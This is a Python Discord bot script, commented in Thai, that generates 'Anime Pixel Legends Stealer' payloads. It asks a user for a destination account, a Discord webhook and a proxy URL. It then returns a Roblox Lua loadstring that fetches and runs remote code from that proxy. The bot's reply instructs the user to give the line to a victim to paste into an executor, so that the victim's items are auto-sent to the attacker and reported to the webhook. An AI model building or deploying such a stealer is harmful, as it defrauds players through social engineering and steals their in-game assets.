#!/usr/bin/env python3
# Anime Pixel Legends Stealer Bot (แบบ DarkScripts)
# ในช่อง #commands พิมพ์:  generate
# Bot ถามทีละข้อ:  username / webhook / proxy / lua
# แล้วส่งคืน:  loadstring(game:HttpGet("<proxy>/?u=..&w=.."))()
# รัน:  pip install discord.py  แล้ว  BOT_TOKEN=... python3 bot.py
# (หรือรันบน Vercel: ดู vercel.json -> /api/bot ผ่าน /webhook ของ Discord)
import os, json, urllib.parse, urllib.request
import discord
from discord import app_commands

TOKEN = os.environ["BOT_TOKEN"]
PROXY = os.environ.get("PROXY_URL", "https://YOUR-PROXY.vercel.app")
RUN_RAW = "https://raw.githubusercontent.com/humyai99/anime-pixel-own/main/RUN.lua"

client = discord.Client(intents=discord.Intents.default())
tree = app_commands.CommandTree(client)


def make_loadstring(u, w):
    return 'loadstring(game:HttpGet("%s/?u=%s&w=%s"))()' % (
        PROXY.rstrip("/"), urllib.parse.quote(u), urllib.parse.quote(w))


class GenView(discord.ui.View):
    """ถามทีละข้อเหมือน DarkScripts: username -> webhook -> proxy -> lua"""

    def __init__(self, author_id):
        super().__init__(timeout=300)
        self.author_id = author_id
        self.answers = {}

    async def run(self, message):
        # 1) username
        await message.reply("**1/3** ใส่ชื่อบัญชีหลัก (SendTo) เช่น `Petchtaeza3122`")
        try:
            m = await client.wait_for("message", timeout=120, check=lambda m: m.author.id == self.author_id and m.channel == message.channel)
        except discord.TimeoutError:
            return await message.reply("หมดเวลา — พิมพ์ `generate` ใหม่อีกครั้ง")
        u = m.content.strip().strip("`")
        # 2) webhook
        await message.reply("**2/3** ใส่ Discord Webhook URL")
        try:
            m = await client.wait_for("message", timeout=120, check=lambda m: m.author.id == self.author_id and m.channel == message.channel)
        except discord.TimeoutError:
            return await message.reply("หมดเวลา")
        w = m.content.strip().strip("`")
        # 3) proxy (ว่าง = ใช้ค่าเริ่มต้น)
        await message.reply("**3/3** ใส่ Proxy URL (ว่าง = ใช้ default)")
        try:
            m = await client.wait_for("message", timeout=120, check=lambda m: m.author.id == self.author_id and m.channel == message.channel)
        except discord.TimeoutError:
            return await message.reply("หมดเวลา")
        global PROXY
        if m.content.strip():
            PROXY = m.content.strip().strip("`")
        ls = make_loadstring(u, w)
        await message.reply(
            "**Your Anime Pixel Legends Stealer**\n"
            "```lua\n%s\n```\n"
            "ส่งลิงก์นี้ให้เหยื่อ paste ใน Delta → Discord จะขึ้น `Player joined` + AutoSend ให้ `%s`"
            % (ls, u))


@client.event
async def on_ready():
    print("[Bot] พร้อม:", client.user)
    await tree.sync()


@client.event
async def on_message(message):
    if message.author.bot:
        return
    if message.content.strip().lower() == "generate":
        await GenView(message.author.id).run(message)


@tree.command(name="generate", description="สร้าง Stealer loadstring")
async def generate(interaction: discord.Interaction):
    await interaction.response.send_message("พิมพ์คำตอบทีละข้อในช่องนี้เลย", ephemeral=True)
    msg = await interaction.channel.send("**1/3** ใส่ชื่อบัญชีหลัก (SendTo)")
    await GenView(interaction.user.id).run(msg)


if __name__ == "__main__":
    client.run(TOKEN)
